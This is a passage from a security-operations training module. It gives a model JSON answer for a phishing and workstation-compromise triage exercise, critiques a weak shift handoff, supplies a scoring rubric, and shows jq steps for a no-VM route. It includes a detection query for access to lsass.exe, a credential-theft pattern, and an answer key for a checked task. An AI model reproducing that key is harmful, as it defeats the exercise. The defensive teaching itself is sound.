{"A-405": {"used": {"answer": "yes", "shown_by": [32, 56]},
           "exposed": ["password", "sessions", "account-data"],
           "replace": ["save-lines", "reset-account", "end-sessions", "check-additions",
                       "change-reused", "block-page", "block-address", "search-logs"],
           "not_known": [{"question": "What was read or changed with the account from 08:41 on?", "ask": "app-logs"},
                         {"question": "Which of the account's later lines are Jordan's own work?", "ask": "owner"}]},
 "A-406": {"used": {"answer": "yes", "shown_by": [65, 67, 71, 75, 79, 81, 86]},
           "exposed": ["password", "sessions", "account-data", "device"],
           "replace": ["isolate", "save-lines", "copy-device", "reset-account", "end-sessions",
                       "check-additions", "other-accounts", "remove-mail", "block-address",
                       "search-logs", "rebuild"],
           "not_known": [{"question": "What did the encoded command do?", "ask": "device"},
                         {"question": "What ran on ws03 after 09:54:20, when EDR stopped sending?", "ask": "silent-source"}]}}
```

Some codes are open to judgment, and `check` accepts both ways: `remove-mail` in the account case, for example, since nothing in the spool shows how Jordan came to the fake page. Two codes never fit. `switch-off` loses what is in memory, and `delete-account` removes the account you still have to examine. A queue with another mix of escalations needs other answers, so work from your own alerts, not from this file.

One closed alert belongs on the page too. A-401 was closed rightly: CHG-1610 covers the addition of `jdoe` to Domain Admins at 08:32:38. But the change ended at 10:32:38. Both domain controllers were still sending after that (dc01 until 11:54:49, dc02 until 11:42:28), and the spool shows no event 4729. So the right is probably still there, and it's an open item: owner Pat, who looks at the group itself by 12:15 and has the identity team remove `jdoe` if he's still in it. The check is a second look at the member list. The spool can't settle it alone, because nobody has shown that it would hold a removal at all.

**A weak handoff for the same seed.** This one is made up, but it reads like many real ones. Its author had every verdict right, so the triage half of `check` says `PASS`. Mark what you would send back before you read the notes.

> **Night shift, November 5.** A-405, P1, Tier 2: Jordan's account was phished and the attacker signed in once. They read nothing, because we saw no more sign-ins from that address. Password to be changed.
>
> A-406, P1, Tier 2: Dana opened a bad attachment, and malware on ws03 sent data to 198.51.100.173 until 09:49:59. It has stopped, so the computer is clean again. Isolate it when somebody has time.
>
> A-401 to A-404 closed as the playbook says. The proxy's clock is wrong and EDR is quiet.
>
> After you close it: both were used. The passwords were exposed. End the sessions, change the passwords, block both addresses. Nothing else is open.

| In the text | What is weak |
| --- | --- |
| "They read nothing, because we saw no more sign-ins" | The spool has no mail, file or portal log, so it can't show what was read. One sign-in is enough to read a mailbox |
| "Dana opened a bad attachment" | `seq` 65 shows that Outlook started PowerShell. It doesn't show what Dana did, or whether it was an attachment or a link |
| "sent data" | The firewall lines show that six connections were allowed, not what or how much went through |
| "It has stopped, so the computer is clean again" | The calls may have stopped for another reason, and EDR has sent nothing since 09:54:20. ws03 still connected out at 10:04:14 (`seq` 92) |
| "when somebody has time" | No name, no time and no check. For a computer that may still be under control, this is the first action |
| "closed as the playbook says" | No change record is named, and nobody is asked whether the Domain Admins membership ended at 10:32:38 |
| "EDR is quiet" | Since when, what nobody can see because of it, and who repairs it |
| "End the sessions, change the passwords" | The wrong way round: whoever holds the old password signs in again. Nothing asks for a copy of the evidence first |
| "Nothing else is open" | The model answer above names what is |

**Score your handoff.** No program reads it, so use these four lines: 2 points for full marks, 1 for half, 0 for neither. Write the four scores and one reason for each below your handoff.

| Line | Full marks (2) | Half marks (1) |
| --- | --- | --- |
| Evidence for each claim | Every statement about what happened names its source and `seq` or time, and says no more than that line shows | Some claims name a line, a time or an address, but one or more go further than that, or the reader has to look for the line |
| Rival explanation | For each escalation, one other explanation that fits the same lines, and what would decide between them | Another explanation is named, but not what would decide, or only one escalation has one |
| What is unknown | Each open question names the missing log or the time a source stopped, and who might have the answer | It says that something is unknown, but not why or who to ask |
| Next step | Each open item has an action, an owner, a time and a check, in the fixed order | There are actions and owners, but a time or a check is missing |

The weak handoff gets 2 of 8: 1 for evidence, since it names an address and a time, but several claims go further than that, 0 for the rival explanation, 0 for what is unknown, and 1 for the next step, and that only just: it has actions and a team, but no time and a wrong order. The model block above gets full marks on the first three lines. Its tables name owners and checks; the times belong in the first part of the handoff, so that part decides your fourth line. If you have 5 or less, repair the line with the lowest score first.

## If your computer can't run a VM

On Windows, run it in the WSL2 Ubuntu 24.04 terminal from Module 1, which needs no VM; the commands above work there exactly as written. Everything in this Mission is plain Python 3 and `jq`, with no root and no network. If you can't install `jq`, do tasks 1 to 4 in Python: each is a few lines over the parsed spool.

Task 9, and the three files it asks for from [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3), are the exception: they need the Wazuh VM, which takes 8 GB of RAM to itself. Without it, use the data pack from [Wazuh in depth: detection](14-07_wazuh-depth.md) (Lesson 14.7). "No Wazuh server? Use the supplied files" in that lesson has the download and the block that extracts it to `~/m14files`. You don't need to do the rest of the lesson first. The pack's `mission-14` folder holds the alerts that a real Wazuh 4.14.10 server, in a Docker container, raised on January 1, 2027 for task 9's log with seeds 100 to 109.

**Task 9 with the files.** Your own seed picks one of the ten. Save `live14.py` from task 9 first and read it, then:

**Linux**

```bash
# Work in the Mission folder
cd ~/mission-14
# Your own seed from the start of the Mission (replace 12)
SEED=12
# 100 plus the last digit of your seed
LIVE=$((100 + SEED % 10))
# Write the log extract for that number, as task 9 does
python3 live14.py make --seed "$LIVE" --out state/live
# Bring the server's alerts for this log, in place of the replay and the ssh command
cp ~/m14files/mission-14/alerts-$LIVE.json alerts.json
```

```text
wrote state/live/bastion.log: 20 lines
```

Read `bastion.log` and decide which line worries you most before you look at the alerts. Then go on in task 9 at "Which alert is the highest", with the same commands, the same `live` object and the same `live14.py check`, which must print `PASS`. Seed 8's printed answer won't pass for your log. Your handoff still gets its sentences on the silent line.

**`queries.txt`.** In place of the six saved searches, write six questions as `jq` filters and run them on the pack. For each, write one line of description, the command, and the count. The first one is done for you:

**Linux**

```bash
# Work in the supplied files
cd ~/m14files
# 1. Password-guessing runs against the portal: count the alerts of rule 100303
jq -r 'select(.rule.id == "100303") | .rule.id' 14-07/alerts.json | wc -l
```

```text
1
```

| Question | File | Count |
| --- | --- | --- |
| 1. Password-guessing runs against the portal | `14-07/alerts.json` | 1 |
| 2. Files added to the watched folder (rule 554) | `14-07/alerts.json` | 1 |
| 3. Suricata alerts that reached the server | `14-07/alerts.json` | 1,312 |
| 4. Everything of level 7 or higher | `14-07/alerts.json` | 100 |
| 5. Addresses blocked by a response (rule 651) | `14-08/alerts.json` | 3 |
| 6. Changes to the list of listening ports (rule 100330) | `14-08/alerts.json` | 2 |

If a count differs, your filter asks another question than the description does. `.rule.level` is a number, so compare it without quotation marks.

**Your rule groups.** Save the rules of Try it Parts 7 and 8 of [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3) as `local_rules.xml` in `~/mission-14`. One check is possible without a server: whether the XML is well formed.

**Linux**

```bash
# Work in the Mission folder
cd ~/mission-14
# Read the file as XML inside one outer element, because a rules file may hold several groups; print each rule's ID and level
python3 -c 'import xml.etree.ElementTree as E; [print(r.get("id"), r.get("level")) for r in E.fromstring("<x>" + open("local_rules.xml").read() + "</x>").iter("rule")]'
```

Four lines must appear: 100200 to 100203, with levels 3, 12, 0 and 8. An error names the line with the broken tag. Write at the top of the file, as an XML comment: "Well-formed XML. Not loaded in a Wazuh server."

**Your three tuning lines.** Part 8's numbers can be counted from the recording itself, because its rules alert once per event. This uses `evt-reg.json`, which you downloaded in [What to log and why](14-01_log-sources.md) (Lesson 14.1):

**Linux**

```bash
# Count the Sysmon events by what the rules look at: all of them, event 10, and event 10 on lsass.exe
jq -s '[.[] | select(.Channel == "Microsoft-Windows-Sysmon/Operational")] | {all: length, event10: (map(select(.EventID == 10)) | length), lsass: (map(select(.EventID == 10 and (.TargetImage | test("\\\\lsass\\.exe$"; "i")))) | length)}' ~/m14lab/process-tree/evt-reg.json
```

```text
{
  "all": 3687,
  "event10": 2322,
  "lsass": 19
}
```

Before tuning, every event is one alert: 3,687. After it, event 10 is silent except on `lsass.exe`: 3,687 - 2,322 + 19 = 1,384. Write the three lines of Part 8 from that: the count before and after, what an analyst can no longer see, and whether rule 100203 is finished.

**What you hand in without the VM.** Everything from tasks 1 to 8 stays as listed under "What to hand in". For the rest:

- The output of `live14.py check` with `PASS`, for the supplied alerts of your number, and your sentences on the silent line.
- `queries.txt` with six `jq` questions and their counts, in place of six saved searches.
- `local_rules.xml` with four rules, checked as XML only.
- Three tuning lines, counted from the recording and not from a queue.
- This declaration, in your own words: "I worked from supplied alerts of a Wazuh 4.14.10 server. I did not run a server or an agent, use the dashboard, load a rule or a tuning change, or see its effect." Put it in the `README.md` of your portfolio record, under "What it does not show", and in one line of `NOTES.md`.

`live14.py check` reads only your `live` answers. No program checks the other four, and none can tell which route you took, so the declaration is yours to make.

---

[Module 14 overview](00_Module_overview.md)
